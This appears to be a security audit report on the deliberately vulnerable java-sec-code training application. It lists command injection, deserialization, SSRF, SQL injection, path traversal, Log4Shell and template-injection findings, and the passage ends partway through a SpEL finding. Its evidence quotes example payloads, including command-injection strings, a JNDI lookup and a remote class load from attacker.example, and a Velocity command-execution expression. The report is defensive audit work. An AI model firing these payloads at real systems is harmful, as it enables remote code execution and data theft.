
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Unauthenticated RMI registry and remote object export
- **File**: `src/main/java/org/joychou/RMI/Server.java:19`
- **CWE**: CWE-306
- **Evidence**:
```
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The server exports `Hello` and creates an RMI registry on the default port 1099 with no authentication, authorization, TLS, or security manager. Any client that can reach the host can look up/list the registry, invoke `sayHello`, and manipulate registry entries such as `bind`/`rebind`/`unbind`/`list`, disrupting the service and exposing bound service names. The traffic is also unencrypted JRMP, so remote interactions are not protected. This should not be exposed on a network interface without authentication and access control.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS command injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
```
- **Explanation**: The `filepath` request parameter is concatenated directly into a shell command string executed via `sh -c`. An attacker can supply `filepath=/tmp;cat /etc/passwd` (as shown in the method's own javadoc) and arbitrary commands are executed on the server with the application's privileges. The command output is returned in the HTTP response, giving the attacker direct command-execution and file-read access.

### [CRITICAL] OS command injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` header is concatenated into a `sh -c` command. A request such as `Host: hacked;cat /etc/passwd` causes the server to run `curl hacked;cat /etc/passwd`, executing arbitrary commands and returning their output in the response. The `curl` invocation also makes the endpoint an SSRF primitive (an attacker-controlled URL/host is fetched server-side).

### [HIGH] Shell command construction with only a blacklist-style filter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:57`
- **CWE**: CWE-78
- **Evidence**:
```
String filterFilePath = SecurityUtil.cmdFilter(filepath);
if (null == filterFilePath) {
    return "Bad boy. I got u.";
}
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: The `filepath` parameter is still interpolated into a `sh -c` string; the only control is `SecurityUtil.cmdFilter`, which is a blacklist-style filter (returns `null` on "bad" input) rather than a safe allowlist or a non-shell execution mechanism. Blacklist filters are bypassable (e.g., alternative shell metacharacters, command substitution, newlines), and any input that passes the filter is still concatenated into a shell string. The endpoint should not be reachable via shell interpolation at all — the command should be invoked without a shell (e.g., `ProcessBuilder` with fixed arguments and no `sh -c`), and input should be validated against a strict allowlist.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected Origin header with credentials (CORS misconfiguration)

- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
@GetMapping("/vuln/origin")
public String vuls1(HttpServletRequest request, HttpServletResponse response) {
    String origin = request.getHeader("origin");
    response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
    response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
    return info;
}
```
- **Explanation**: The endpoint copies the attacker-controlled `Origin` request header verbatim into `Access-Control-Allow-Origin` and simultaneously enables `Access-Control-Allow-Credentials: true`. Any website the victim visits can issue a credentialed cross-origin request to `/cors/vuln/origin` (e.g., via `fetch(..., { credentials: 'include' })` or an `<img>`/XHR with credentials) and read the response body (`{"name": "JoyChou", "phone": "18200001111"}`), because the browser will honor the reflected origin. This defeats the same-origin policy for authenticated/cookie-bearing requests and exposes the returned data to arbitrary third-party origins. The fix is to validate the `Origin` header against a strict allowlist (as done in the `/sec/checkOrigin` handler) and never reflect it blindly when credentials are allowed.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unauthenticated unsafe deserialization of attacker-controlled cookie (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:50`
- **CWE**: CWE-502
- **Evidence**:
```
        String rememberMe = cookie.getValue();
        byte[] decoded = Base64.getDecoder().decode(rememberMe);

        ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
        ObjectInputStream in = new ObjectInputStream(bytes);
        in.readObject();
        in.close();
```
- **Explanation**: The endpoint `/deserialize/rememberMe/vuln` reads the `REMEMBER_ME_COOKIE` cookie, Base64-decodes it, and passes it straight to `ObjectInputStream.readObject()` with no filtering, allowlist, or authentication. Any unauthenticated client can supply a serialized payload (e.g., a Commons-Collections/ysoserial gadget chain) in the cookie and achieve arbitrary code execution on the server. The class javadoc even documents the PoC (`ysoserial.jar CommonsCollections5`). This is a full remote code execution vector.

### [CRITICAL] Unauthenticated Jackson polymorphic deserialization of untrusted input (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```
        ObjectMapper mapper = new ObjectMapper();
        mapper.enableDefaultTyping();
        try {
            Object obj = mapper.readValue(payload, Object.class);
            mapper.writeValueAsString(obj);
```
- **Explanation**: `/deserialize/jackson` accepts a `payload` parameter (no authentication, no validation) and deserializes it with `enableDefaultTyping()`, which lets Jackson instantiate arbitrary classes listed in the JSON (default typing). An attacker can supply a crafted JSON document with a gadget class (e.g., known Jackson/gadget-chain classes on the classpath) and trigger remote code execution. `readValue(payload, Object.class)` combined with default typing is the classic vulnerable pattern; the `IOException` catch does not prevent execution of the gadget.

### [MEDIUM] Blacklist-based deserialization filter is incomplete and unauthenticated
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76`
- **CWE**: CWE-502
- **Evidence**:
```
            AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
            in.readObject();
            in.close();
```
- **Explanation**: `/deserialize/rememberMe/security` still deserializes the attacker-controlled cookie; it only relies on `AntObjectInputStream` throwing `InvalidClassException` for a blacklist of classes. Blacklist filtering is inherently incomplete — any gadget class not on the list (or a different gadget chain not using the blocked classes) still deserializes, and the endpoint is unauthenticated. The `catch (InvalidClassException e)` also silently swallows only that specific exception, leaving other deserialization failures (and any non-blocked gadget) unhandled. This is not a safe boundary; an allowlist (or disabling deserialization entirely) is required.

_No vulnerabilities found._

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Unsafe deserialization of attacker-controlled JSON (Fastjson auto-type gadget chain → RCE)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: `params` is raw, attacker-controlled request body (`@RequestBody String params`) and is parsed with the default `JSON.parseObject(...)`, which in the alibaba Fastjson versions this code targets enables auto-type (`@type`) deserialization of arbitrary classes. An attacker can submit a JSON object with an attacker-chosen `@type` and crafted fields (e.g., the TemplatesImpl/xalan gadget chain referenced by the payload embedded in this same file's `main` method) to instantiate and execute code in the server JVM. Impact: unauthenticated remote code execution / arbitrary class instantiation on the host running the application. The endpoint is reachable without any authentication, so any network client can trigger it.

### [LOW] Exception details returned to the client
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:26`
- **CWE**: CWE-209
- **Evidence**:
```
return e.toString();
```
- **Explanation**: The catch block returns the raw exception string (class name, message, and potentially internal stack-trace-adjacent details) directly in the HTTP response. This leaks internal implementation details (class names, parser internals, file paths in messages) that help an attacker craft further payloads against the deserialization endpoint. It is a minor information-disclosure issue layered on top of the primary deserialization flaw.

Note: the file also embeds a working exploit payload (a `TemplatesImpl` gadget-chain JSON) inside `main()` and parses it with `Feature.SupportNonPublicField`. That is exploit code shipped in the source tree — it should not be present in a deployed artifact — but it is not itself a separate reachable vulnerability; it is evidence of the same underlying deserialization risk.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Arbitrary file write via path traversal in unauthenticated upload endpoint
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `POST /file/upload` is unauthenticated and performs no validation on the uploaded file (no suffix/MIME/content check). The client-supplied `getOriginalFilename()` is concatenated directly onto `/tmp/` and used as the target path. A filename such as `../../etc/cron.d/evil` or `../../.ssh/authorized_keys` resolves outside `/tmp/`, and `Files.write` writes attacker-controlled bytes there. This yields arbitrary file write with attacker-controlled content anywhere the application process can write (e.g. webroot, cron, SSH keys, application config), leading to remote code execution / persistence.

### [HIGH] Path traversal in picture upload — arbitrary file write outside /tmp
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
String fileName = multifile.getOriginalFilename();
...
String filePath = UPLOADED_FOLDER + fileName;
...
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `POST /file/upload/picture` validates the suffix, MIME type and image content, but still writes the file to `UPLOADED_FOLDER + multifile.getOriginalFilename()` with the unsanitized original name. A filename containing `../` (e.g. `../../webroot/evil.jpg`) passes the `.jpg` suffix check and the ImageIO content check (the bytes are a valid image), yet lands outside `/tmp/`. The attacker obtains an arbitrary-file-write primitive (limited to image-content bytes, but with attacker-controlled path and name), e.g. overwriting legitimate files served by the application or files in a writable webroot. Note `convert()` (line 178) has the same flaw: `suffix` is taken from the original filename, so a filename like `x.jpg/../../../etc/evil` makes `randomFilePath` resolve outside `/tmp/` and is written before any validation (line 186).

### [HIGH] Arbitrary file deletion via attacker-controlled path
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:107`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
String filePath = UPLOADED_FOLDER + fileName;
...
if (!suffixFlag) {
    logger.error("[-] Suffix error: " + Suffix);
    deleteFile(filePath);
    return "Upload failed. Illeagl picture.";
}
```
```java
private void deleteFile(String filePath) {
    File delFile = new File(filePath);
    if(delFile.isFile() && delFile.exists()) {
        if (delFile.delete()) {
```
- **Explanation**: `deleteFile(filePath)` is called with `filePath = "/tmp/" + fileName` on every failure path (suffix check, MIME check, image-content check, write error — lines 107, 125, 136, 148). Because `fileName` is attacker-controlled, a filename containing `../` makes the deletion target any file the process can delete (e.g. `../../etc/cron.d/x` or an application config file). The suffix check itself is bypassed for deletion purposes: a filename like `../../etc/cron.d/x` produces a suffix that fails the whitelist, triggering `deleteFile` on the traversal path. This is an unauthenticated arbitrary-file-deletion primitive, which can destroy application data, configuration, or logs.

## src/main/java/org/joychou/controller/Jwt.java

### [HIGH] Authentication JWT cookie set without HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40`
- **CWE**: CWE-1004
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The session-bearing JWT cookie is created with `Secure` but never with `HttpOnly`. Any JavaScript running on the origin (e.g., via an XSS flaw elsewhere in the app) can read the token with `document.cookie` and exfiltrate it. The attacker can then replay the captured JWT as a bearer credential to impersonate the victim user. Setting `cookie.setHttpOnly(true)` (and ideally using `response.addHeader` with a `Set-Cookie` containing `HttpOnly`) closes this.

### [LOW] Authentication cookie missing SameSite attribute and state-changing GET endpoint
- **File**: `src/main/java/org/joychou/controller/Jwt.java:31`
- **CWE**: CWE-352
- **Evidence**:
```java
@GetMapping("/createToken")
public String createToken(HttpServletResponse response, HttpServletRequest request) {
    ...
    if (!CookieUtils.deleteCookie(response, COOKIE_NAME)){
        return String.format("%s cookie delete failed", COOKIE_NAME);
    }
    String token = JwtUtils.generateTokenByJavaJwt(loginUser);
    Cookie cookie = new Cookie(COOKIE_NAME, token);
    cookie.setMaxAge(86400);    // 1 DAY
    cookie.setPath("/");
    cookie.setSecure(true);
    response.addCookie(cookie);
```
- **Explanation**: The cookie is not given a `SameSite` attribute, and the endpoint that mutates authentication state (deleting the old cookie and issuing a fresh JWT) is exposed via a plain `@GetMapping`. A cross-site request (e.g., a victim visiting an attacker page that loads `/jwt/createToken`) can trigger the state change, and the token-bearing cookie will be sent on cross-site GETs. Although the attacker cannot read the response cross-origin, the missing `SameSite` plus GET-based state change weakens CSRF protection for the authentication cookie; setting `SameSite=Lax`/`Strict` (via `Set-Cookie`) and moving the state-changing action to a non-GET method would harden it.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Unsanitized user input passed to vulnerable Log4j logger enabling JNDI injection (Log4Shell)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-94
- **Evidence**:
```
    @RequestMapping(value = "/log4j")
    public String log4j(String token) {
        logger.error(token);
        return token;
    }
```
- **Explanation**: The `token` request parameter is attacker-controlled and is passed directly to `logger.error(token)`. With vulnerable Log4j 2.x (e.g., < 2.15.0), the message string is interpreted as a lookup expression, so a request such as `GET /log4j?token=${jndi:ldap://attacker.example/0iun75}` causes the JVM to resolve a remote LDAP/JNDI reference. This can be used to fetch and load attacker-controlled objects (remote code execution), reach internal services (SSRF), or exfiltrate data. The same pattern exists in the `main()` method (`logger.error(poc)` at line 26), but the exploitable surface is the unauthenticated HTTP endpoint. Fix by upgrading Log4j to a patched version (>= 2.17.1 / 2.12.4), disabling JNDI lookups, and never logging raw user input without sanitization.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Arbitrary file read via unauthenticated path traversal
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24`
- **CWE**: CWE-22 (Path Traversal)
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
    return new String(Base64.encodeBase64(data));
}
```
- **Explanation**: The `/path_traversal/vul` endpoint accepts a client-controlled `filepath` with no validation, authentication, or authorization, and reads and returns the file's contents (base64-encoded) to the caller. An attacker can request `/path_traversal/vul?filepath=../../../../../etc/passwd` (or an absolute path such as `/etc/passwd` or `C:\Windows\win.ini`) to exfiltrate arbitrary readable files — credentials, keys, application config, etc.

### [HIGH] "Secure" endpoint discards the filtered path and uses the raw user input
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:31`
- **CWE**: CWE-22 (Path Traversal) / CWE-284 (Improper Access Control)
- **Evidence**:
```
if (SecurityUtil.pathFilter(filepath) == null) {
    logger.info("Illegal file path: " + filepath);
    return "Bad boy. Illegal file path.";
}
return getImgBase64(filepath);
```
- **Explanation**: The "secure" variant only rejects the request when `SecurityUtil.pathFilter(filepath)` returns `null`; otherwise it ignores the filter's return value entirely and passes the original, unsanitized `filepath` to `getImgBase64()`. If the filter is intended to return a sanitized/validated path, the filter result is discarded and the raw traversal input is still used, so the endpoint is bypassable (e.g., any input the filter accepts or that does not return `null`). Additionally, rejection is based solely on a null return — an implementation that returns the path unchanged on success (or an exception-swallowing filter) provides no real protection. The filtered path must be assigned and used instead of the raw `filepath` (e.g., `filepath = SecurityUtil.pathFilter(filepath);`), and the check should reject on failure rather than on a null sentinel.

Note: the "sec" endpoint also lacks authentication/authorization (no security annotations or guards anywhere in this controller), so both endpoints are reachable by any client.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Unauthenticated expression injection leading to remote code execution
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94
- **Evidence**:
```
@RequestMapping("/vuln1")
public String vuln1(HttpServletRequest req) throws Exception{
    String express = WebUtils.getRequestBody(req);
    System.out.println(express);
    ExpressRunner runner = new ExpressRunner();
    DefaultContext<String, Object> context = new DefaultContext<String, Object>();
    Object r = runner.execute(express, context, null, true, false);
    System.out.println(r);
    return r.toString();
}
```
- **Explanation**: The `/vuln1` endpoint has no authentication or authorization and evaluates the raw request body as a QLExpress expression with security-risk methods enabled (the `true` argument to `execute`). The endpoint's own comment documents the intended attack: `classLoader = new java.net.URLClassLoader([new java.net.URL(url)]); classLoader.loadClass('Hello').newInstance();`. An attacker can POST an expression that loads a remote class from an attacker-controlled URL and instantiates it, achieving arbitrary code execution in the application's JVM (e.g., `http://attacker.example/Hello.class`). Because the endpoint is unauthenticated and the result is returned, this is a full remote code execution primitive with no access control.

_No other vulnerabilities found._

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] Unauthenticated remote command execution via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    StringBuilder sb = new StringBuilder();

    try {
        Process p = run.exec(cmd);
```
- **Explanation**: The endpoint takes an attacker-controlled `cmd` query parameter with no authentication, authorization, or input validation and passes it directly to `Runtime.exec()`, which on Unix invokes the shell. Any unauthenticated remote user can execute arbitrary commands on the host (e.g. `/rce/runtime/exec?cmd=id`) and read the output in the HTTP response.

### [CRITICAL] Unauthenticated remote command execution via ProcessBuilder with shell
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
Process p = processBuilder.start();
```
- **Explanation**: The `cmd` parameter is passed verbatim as the argument to `/bin/sh -c`, so any unauthenticated request to `/rce/ProcessBuilder?cmd=<payload>` executes arbitrary shell commands with the privileges of the application process. Output is reflected in the response body.

### [CRITICAL] Arbitrary remote code execution via sandboxed script engine with remote load
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```
ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is interpolated into a `load("...")` statement and evaluated by the Nashorn JS engine. An attacker can supply a URL pointing to a malicious script (e.g. `http://attacker/zz.js`), causing the server to fetch and execute arbitrary JavaScript with full access to the JVM (e.g. `java.lang.Runtime.getRuntime().exec(...)`), achieving RCE. This also constitutes an SSRF primitive since the server fetches attacker-supplied URLs.

### [CRITICAL] Unsafe SnakeYAML deserialization leading to code execution
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```
@GetMapping("/vuln/yarm")
public void yarm(String content) {
    Yaml y = new Yaml();
    y.load(content);
}
```
- **Explanation**: `new Yaml()` uses the default (unsafe) constructor, which permits arbitrary class instantiation from YAML. An unauthenticated attacker can POST/GET a crafted YAML payload (e.g. a `!!javax.script.ScriptEngineManager` / `URLClassLoader` payload) to `/rce/vuln/yarm?content=...` and achieve arbitrary code execution on the server. Note the sibling `/sec/yarm` endpoint uses `SafeConstructor`, confirming this endpoint is intentionally/unintentionally insecure.

### [CRITICAL] Arbitrary code execution via GroovyShell evaluation
- **File**: `src/main/java/org/joychou/controller/Rce.java:129`
- **CWE**: CWE-94
- **Evidence**:
```
@GetMapping("groovy")
public void groovyshell(String content) {
    GroovyShell groovyShell = new GroovyShell();
    groovyShell.evaluate(content);
}
```
- **Explanation**: The `content` parameter is passed unvalidated to `GroovyShell.evaluate()`, which compiles and executes arbitrary Groovy code. Any unauthenticated user can send `/rce/groovy?content="open -a Calculator".execute()` or a equivalent `Runtime.exec` payload to run commands on the host.

### [HIGH] Unauthenticated debug endpoints exposing command execution and /tmp file creation
- **File**: `src/main/java/org/joychou/controller/Rce.java:134`
- **CWE**: CWE-284
- **Evidence**:
```
public static void main(String[] args) throws Exception{
    Runtime.getRuntime().exec("touch /tmp/x");
}
```
- **Explanation**: The class is a demo/debug controller with no authentication, authorization, or environment gating. All `/rce/**` endpoints are exposed to any caller, and the default entrypoint executes a shell command at startup. In a deployed environment this grants unauthenticated attackers direct access to command execution primitives and filesystem side effects.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL injection via string concatenation in JDBC `Statement` (`/sqli/jdbc/vuln`)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL string and executed via a plain `Statement`. An attacker can submit e.g. `username=joychou' OR '1'='1` to bypass the filter, or `' UNION SELECT ...` to extract arbitrary data. Combined with the response construction below, the endpoint returns every matching user's `username: password` to the caller, enabling full credential dumping with a single unauthenticated request.

### [CRITICAL] SQL injection via incorrect `PreparedStatement` use (`/sqli/jdbc/ps/vuln`)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: `PreparedStatement` is only safe when the query uses `?` placeholders. Here the user input is concatenated into the SQL before preparation, so the parameter binding provides no protection. The documented payload `username=joychou' or 'a'='a` (and any UNION/boolean-based injection) executes as-is, dumping the `users` table including passwords into the response.

### [HIGH] Unauthenticated MyBatis injection endpoints (`/sqli/mybatis/vuln01`, `vuln02`, `orderby/vuln03`)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:182`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
...
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: Raw, unvalidated request parameters are passed straight into mapper methods whose class/doc comments (`vuln01`, `vuln02`, `orderby/vuln03`, e.g. `select * from users order by id desc-- asc`) are explicitly documented as injection-vulnerable. The endpoints require no authentication and return full `User` objects (including passwords) to anyone who can reach the service.

### [HIGH] Sensitive credential disclosure in HTTP responses
- **File**: `src/main/java/org/joychou/controller/SQLI.java:71`
- **CWE**: CWE-200
- **Evidence**:
```java
String res_name = rs.getString("username");
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
result.append(info);
```
- **Explanation**: Every JDBC endpoint (`/jdbc/vuln`, `/jdbc/sec`, `/jdbc/ps/vuln`) reads the `password` column and returns `username: password` in the plain-text HTTP response body. Combined with the unauthenticated, injectable endpoints, any remote caller can harvest the entire credential store. (The same pattern repeats at lines 115-118 and 156-159, and the MyBatis endpoints return `User` objects that include passwords.)

### [MEDIUM] Missing authentication/authorization on all `/sqli` endpoints
- **File**: `src/main/java/org/joychou/controller/SQLI.java:26`
- **CWE**: CWE-306
- **Evidence**:
```java
@RestController
@RequestMapping("/sqli")
public class SQLI {
```
- **Explanation**: The controller applies no security annotations, role checks, or authentication requirements to any mapping. All endpoints (including the vulnerable ones and the credential-returning ones) are reachable by any anonymous caller, which is what makes the injection and disclosure issues directly exploitable over the network.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Unauthenticated arbitrary file read via `file://` in `/openStream`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:127`
- **CWE**: CWE-918 / CWE-22
- **Evidence**:
```
URL u = new URL(url);
int length;
byte[] bytes = new byte[1024];
inputStream = u.openStream(); // send request
outputStream = response.getOutputStream();
while ((length = inputStream.read(bytes)) > 0) {
    outputStream.write(bytes, 0, length);
}
```
- **Explanation**: The endpoint takes an attacker-controlled `url` with no protocol allow-list, no `SecurityUtil` hook, and no authentication, then streams the response body back to the caller. An attacker can request `/ssrf/openStream?url=file:///etc/passwd` (or any internal HTTP/FTP/JAR/NETDOC URL) and read arbitrary local files or internal services directly. The response is streamed back verbatim, so there is no filtering of the contents.

### [CRITICAL] Unauthenticated SSRF with arbitrary protocol in `/urlConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:45`
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: No protocol validation, no SSRF hook, no auth. The javadoc itself documents `file:///etc/passwd` as a working payload. The server makes the request and returns the response body, giving the attacker full read access to internal services and local files.

### [HIGH] Unauthenticated SSRF in `/HttpURLConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:88`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: No `SecurityUtil.startSSRFHook()` and no protocol check (unlike the `/sec` variant). Attacker-controlled URL is fetched server-side and the response is returned, enabling internal network access and file reads.

### [HIGH] Unauthenticated SSRF in `/HttpSyncClients/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:266`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: No protection hook or URL validation; arbitrary server-side request with the response returned to the caller.

### [HIGH] Unauthenticated SSRF in `/restTemplate/vuln1` and `/restTemplate/vuln2`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:277`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln1")
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}

@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: Both variants take an attacker-controlled URL with no validation or SSRF hook and return the response. `vuln2` additionally follows redirects by default, so a public URL can be used to bounce the request to internal/metadata endpoints.

### [HIGH] Unauthenticated SSRF in `/hutool/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:299`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: No validation, no hook, no auth; response body is returned to the caller.

### [HIGH] DNS-rebinding SSRF bypass via unverified redirect and global JVM property mutation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: Two concrete weaknesses: (1) the check is explicitly "without redirect", so a public URL that redirects to an internal/metadata address passes validation and is then fetched; (2) the endpoint mutates the global JVM security property `networkaddress.cache.negative.ttl` to 0 on every request, disabling DNS negative-cache TTL JVM-wide, which defeats DNS-rebinding mitigation for the whole process (and is a cross-request, cross-tenant state change). Combined with `HttpUtil.get`, this allows rebinding-style SSRF to internal services.

### [MEDIUM] SSRF endpoints are all unauthenticated
- **File**: `src/main/java/org/joychou/controller/SSRF.java:28`
- **CWE**: CWE-306
- **Evidence**:
```
@RestController
@RequestMapping("/ssrf")
public class SSRF {
```
- **Explanation**: The controller has no `@PreAuthorize`/security annotations and no login/session check on any endpoint (`/urlConnection/vuln`, `/openStream`, `/HttpURLConnection/vuln`, `/HttpSyncClients/vuln`, `/restTemplate/*`, `/hutool/vuln`, `/dnsrebind/vuln`). Any unauthenticated network caller can reach the vulnerable paths, so the SSRF/file-read impact is reachable by any client.

Note: The `/sec` endpoints (e.g., `/urlConnection/sec`, `/HttpURLConnection/sec`, `/request/sec`, `/httpclient/sec`, `/Jsoup/sec`, `/IOUtils/sec`, `/ImageIO/sec`, `/okhttp/sec`, `/commonsHttpClient/sec`) are not flagged here because they route through `SecurityUtil.startSSRFHook()`/`isHttp()`; their effectiveness depends on the unseen `SecurityUtil` implementation, so they are not reported as vulnerable.

## src/main/java/org/joychou/controller/SSTI.java

### [SEVERITY] CRITICAL Server-Side Template Injection (SSTI) in Velocity template evaluation

- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336 (Improper Neutralization of Special Elements Used in a Template Engine) / CWE-94
- **Evidence**:
```
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();

    VelocityContext context = new VelocityContext();

    context.put("author", "Elliot A.");
    context.put("address", "217 E Broadway");
    context.put("phone", "555-1337");

    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The `template` request parameter is passed directly into `Velocity.evaluate()` without any sanitization or sandboxing. Velocity evaluates the template as executable Velocity/Java code, so an attacker controls the code executed server-side. The class's own javadoc documents a working payload that uses reflection (`$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec(...)`) to run arbitrary operating-system commands, e.g. opening a calculator. Because this runs in the context of the application server, an unauthenticated remote attacker can achieve arbitrary code execution (and, through it, full host compromise) via a single GET request to `/ssti/velocity?template=...`. The fix is to never pass user input to `Velocity.evaluate`; use a sandboxed/safe rendering mode or render only trusted templates.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL injection leading to arbitrary code execution (vuln1)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-94
- **Evidence**:
```java
ExpressionParser parser = new SpelExpressionParser();
